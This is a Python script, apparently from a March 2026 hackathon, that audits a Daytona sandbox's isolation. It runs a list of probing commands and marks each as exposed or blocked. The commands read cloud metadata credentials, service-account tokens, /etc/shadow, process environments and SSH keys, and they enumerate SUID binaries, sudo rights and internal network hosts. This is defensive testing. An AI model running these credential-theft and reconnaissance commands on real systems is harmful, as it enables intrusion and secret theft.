#!/usr/bin/env python3
"""
Security Attack Scenarios for Sandbox Platforms
AI Tinkerers Hackathon — March 7, 2026

Runs inside a Daytona sandbox to test security boundaries.
"""
import os
import time
import json
from dotenv import load_dotenv
from daytona_sdk import Daytona, DaytonaConfig

load_dotenv()

ATTACKS = [
    # === ATTACK 1: Cloud Metadata Theft ===
    {
        "name": "AWS Metadata - Instance Identity",
        "category": "metadata_theft",
        "cmd": "curl -s --connect-timeout 3 http://169.254.169.254/latest/dynamic/instance-identity/document 2>&1",
        "severity": "CRITICAL",
    },
    {
        "name": "AWS Metadata - IAM Credentials",
        "cmd": "curl -s --connect-timeout 3 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>&1",
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },
    {
        "name": "AWS Metadata - User Data (boot scripts)",
        "cmd": "curl -s --connect-timeout 3 http://169.254.169.254/latest/user-data 2>&1",
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },
    {
        "name": "AWS Metadata - All top-level",
        "cmd": "curl -s --connect-timeout 3 http://169.254.169.254/latest/meta-data/ 2>&1",
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },
    {
        "name": "GCP Metadata - Project Info",
        "cmd": 'curl -s --connect-timeout 3 -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/project/ 2>&1',
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },
    {
        "name": "GCP Metadata - Service Account Token",
        "cmd": 'curl -s --connect-timeout 3 -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token 2>&1',
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },
    {
        "name": "Azure Metadata - Instance",
        "cmd": 'curl -s --connect-timeout 3 -H "Metadata: true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01" 2>&1',
        "category": "metadata_theft",
        "severity": "CRITICAL",
    },

    # === ATTACK 2: Environment Variable Exfiltration ===
    {
        "name": "Process 1 environ (init process)",
        "cmd": "cat /proc/1/environ 2>&1 | tr '\\0' '\\n' | head -30",
        "category": "env_exfil",
        "severity": "HIGH",
    },
    {
        "name": "Self environ",
        "cmd": "cat /proc/self/environ 2>&1 | tr '\\0' '\\n' | head -30",
        "category": "env_exfil",
        "severity": "HIGH",
    },
    {
        "name": "Grep for secrets in env",
        "cmd": "env 2>&1 | grep -iE '(key|token|secret|password|credential|auth)' | head -20",
        "category": "env_exfil",
        "severity": "HIGH",
    },

    # === ATTACK 3: Filesystem Access ===
    {
        "name": "/etc/shadow (password hashes)",
        "cmd": "cat /etc/shadow 2>&1 | head -5",
        "category": "filesystem",
        "severity": "CRITICAL",
    },
    {
        "name": "/etc/passwd (user list)",
        "cmd": "cat /etc/passwd 2>&1",
        "category": "filesystem",
        "severity": "LOW",
    },
    {
        "name": "/root directory listing",
        "cmd": "ls -la /root/ 2>&1",
        "category": "filesystem",
        "severity": "MEDIUM",
    },
    {
        "name": "SSH keys",
        "cmd": "find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.pem' 2>/dev/null | head -10",
        "category": "filesystem",
        "severity": "CRITICAL",
    },
    {
        "name": "Docker socket",
        "cmd": "ls -la /var/run/docker.sock 2>&1",
        "category": "filesystem",
        "severity": "CRITICAL",
    },
    {
        "name": "Kubernetes service account",
        "cmd": "ls -la /var/run/secrets/kubernetes.io/ 2>&1 && cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>&1 | head -1",
        "category": "filesystem",
        "severity": "CRITICAL",
    },

    # === ATTACK 4: Container Escape Vectors ===
    {
        "name": "Linux capabilities",
        "cmd": "cat /proc/1/status 2>&1 | grep -i cap",
        "category": "container_escape",
        "severity": "HIGH",
    },
    {
        "name": "Cgroup info",
        "cmd": "cat /proc/1/cgroup 2>&1",
        "category": "container_escape",
        "severity": "MEDIUM",
    },
    {
        "name": "Mount info (what's mounted)",
        "cmd": "mount 2>&1 | head -20",
        "category": "container_escape",
        "severity": "MEDIUM",
    },
    {
        "name": "Kernel version (exploit surface)",
        "cmd": "uname -a 2>&1",
        "category": "container_escape",
        "severity": "LOW",
    },
    {
        "name": "Seccomp status",
        "cmd": "cat /proc/1/status 2>&1 | grep -i seccomp",
        "category": "container_escape",
        "severity": "HIGH",
    },
    {
        "name": "AppArmor profile",
        "cmd": "cat /proc/1/attr/current 2>&1",
        "category": "container_escape",
        "severity": "HIGH",
    },

    # === ATTACK 5: Network Probing ===
    {
        "name": "DNS resolver config",
        "cmd": "cat /etc/resolv.conf 2>&1",
        "category": "network",
        "severity": "LOW",
    },
    {
        "name": "Docker gateway probe",
        "cmd": "curl -s --connect-timeout 2 http://172.17.0.1 2>&1 | head -5",
        "category": "network",
        "severity": "HIGH",
    },
    {
        "name": "Kubernetes DNS probe",
        "cmd": "nslookup kubernetes.default.svc.cluster.local 2>&1 | head -10",
        "category": "network",
        "severity": "HIGH",
    },
    {
        "name": "Internal network scan (10.x)",
        "cmd": "curl -s --connect-timeout 1 http://10.0.0.1 2>&1 | head -3",
        "category": "network",
        "severity": "MEDIUM",
    },
    {
        "name": "Network interfaces",
        "cmd": "ip addr show 2>&1 || ifconfig 2>&1",
        "category": "network",
        "severity": "LOW",
    },
    {
        "name": "Open ports on localhost",
        "cmd": "ss -tlnp 2>&1 || netstat -tlnp 2>&1",
        "category": "network",
        "severity": "MEDIUM",
    },
    {
        "name": "ARP table (neighbor discovery)",
        "cmd": "ip neigh show 2>&1 || arp -a 2>&1",
        "category": "network",
        "severity": "MEDIUM",
    },

    # === ATTACK 6: Privilege Escalation ===
    {
        "name": "SUID binaries",
        "cmd": "find / -perm -4000 -type f 2>/dev/null | head -15",
        "category": "privesc",
        "severity": "HIGH",
    },
    {
        "name": "Sudo access",
        "cmd": "sudo -l 2>&1 | head -10",
        "category": "privesc",
        "severity": "HIGH",
    },
    {
        "name": "Writable system directories",
        "cmd": "find /etc /usr/bin /usr/sbin -writable -type f 2>/dev/null | head -10",
        "category": "privesc",
        "severity": "HIGH",
    },

    # === ATTACK 7: Data Exfiltration Capability ===
    {
        "name": "Can we curl out? (HTTP)",
        "cmd": "curl -s --connect-timeout 3 -o /dev/null -w '%{http_code}' http://httpbin.org/get 2>&1",
        "category": "exfil",
        "severity": "MEDIUM",
    },
    {
        "name": "Can we curl out? (HTTPS)",
        "cmd": "curl -s --connect-timeout 3 -o /dev/null -w '%{http_code}' https://httpbin.org/get 2>&1",
        "category": "exfil",
        "severity": "MEDIUM",
    },
    {
        "name": "Can we use DNS exfil?",
        "cmd": "nslookup test.exfil.example.com 2>&1 | head -5",
        "category": "exfil",
        "severity": "HIGH",
    },
    {
        "name": "Can we install packages?",
        "cmd": "pip install --dry-run requests 2>&1 | head -5",
        "category": "exfil",
        "severity": "MEDIUM",
    },
]


def run_security_audit():
    print("=" * 70)
    print("SANDBOX SECURITY ATTACK REPORT")
    print("=" * 70)
    print(f"Platform: Daytona")
    print(f"Time: {time.strftime('%Y-%m-%d %H:%M:%S %Z')}")
    print()

    daytona = Daytona(DaytonaConfig(api_key=os.environ["DAYTONA_API_KEY"]))

    print("[*] Creating sandbox for security testing...")
    t0 = time.time()
    sandbox = daytona.create()
    create_ms = (time.time() - t0) * 1000
    print(f"[+] Sandbox {sandbox.id} created in {create_ms:.0f}ms")
    print()

    results = []
    categories = {}

    for i, attack in enumerate(ATTACKS, 1):
        name = attack["name"]
        cmd = attack["cmd"]
        severity = attack["severity"]
        category = attack["category"]

        print(f"[{i}/{len(ATTACKS)}] {severity:8s} | {name}")

        try:
            t0 = time.time()
            response = sandbox.process.exec(cmd)
            elapsed = (time.time() - t0) * 1000
            output = response.result.strip() if response.result else ""
            exit_code = response.exit_code

            # Determine if the attack "succeeded" (bad for security)
            success = False
            if exit_code == 0 and output and "denied" not in output.lower() and "not found" not in output.lower() and "no such" not in output.lower():
                success = True

            status = "EXPOSED" if success else "BLOCKED"
            color = "!!!" if success and severity in ("CRITICAL", "HIGH") else ("!" if success else "ok")

            result = {
                "name": name,
                "category": category,
                "severity": severity,
                "status": status,
                "exit_code": exit_code,
                "output": output[:500],
                "elapsed_ms": round(elapsed),
            }
            results.append(result)

            if category not in categories:
                categories[category] = {"exposed": 0, "blocked": 0}
            if success:
                categories[category]["exposed"] += 1
            else:
                categories[category]["blocked"] += 1

            # Print abbreviated output
            output_preview = output[:120].replace("\n", " | ") if output else "(empty)"
            print(f"         {color:3s} [{status:7s}] exit={exit_code} ({elapsed:.0f}ms)")
            print(f"             {output_preview}")
            print()

        except Exception as e:
            print(f"         ERR {type(e).__name__}: {e}")
            results.append({
                "name": name,
                "category": category,
                "severity": severity,
                "status": "ERROR",
                "error": str(e),
            })
            print()

    # Summary
    print()
    print("=" * 70)
    print("SECURITY AUDIT SUMMARY")
    print("=" * 70)

    total_exposed = sum(c["exposed"] for c in categories.values())
    total_blocked = sum(c["blocked"] for c in categories.values())
    print(f"\nTotal: {total_exposed} EXPOSED / {total_blocked} BLOCKED / {len(results)} total tests")
    print()

    for cat, counts in sorted(categories.items()):
        print(f"  {cat:20s}: {counts['exposed']} exposed, {counts['blocked']} blocked")

    print()
    print("CRITICAL/HIGH EXPOSURES:")
    for r in results:
        if r["status"] == "EXPOSED" and r["severity"] in ("CRITICAL", "HIGH"):
            print(f"  [{r['severity']:8s}] {r['name']}")
            if "output" in r:
                print(f"             {r['output'][:200]}")

    # Save results
    with open("/tmp/security_results.json", "w") as f:
        json.dump({"results": results, "categories": categories, "sandbox_id": sandbox.id}, f, indent=2)
    print(f"\nFull results saved to /tmp/security_results.json")

    # Cleanup
    print(f"\n[*] Keeping sandbox {sandbox.id} alive for manual investigation...")
    return sandbox, results


if __name__ == "__main__":
    sandbox, results = run_security_audit()
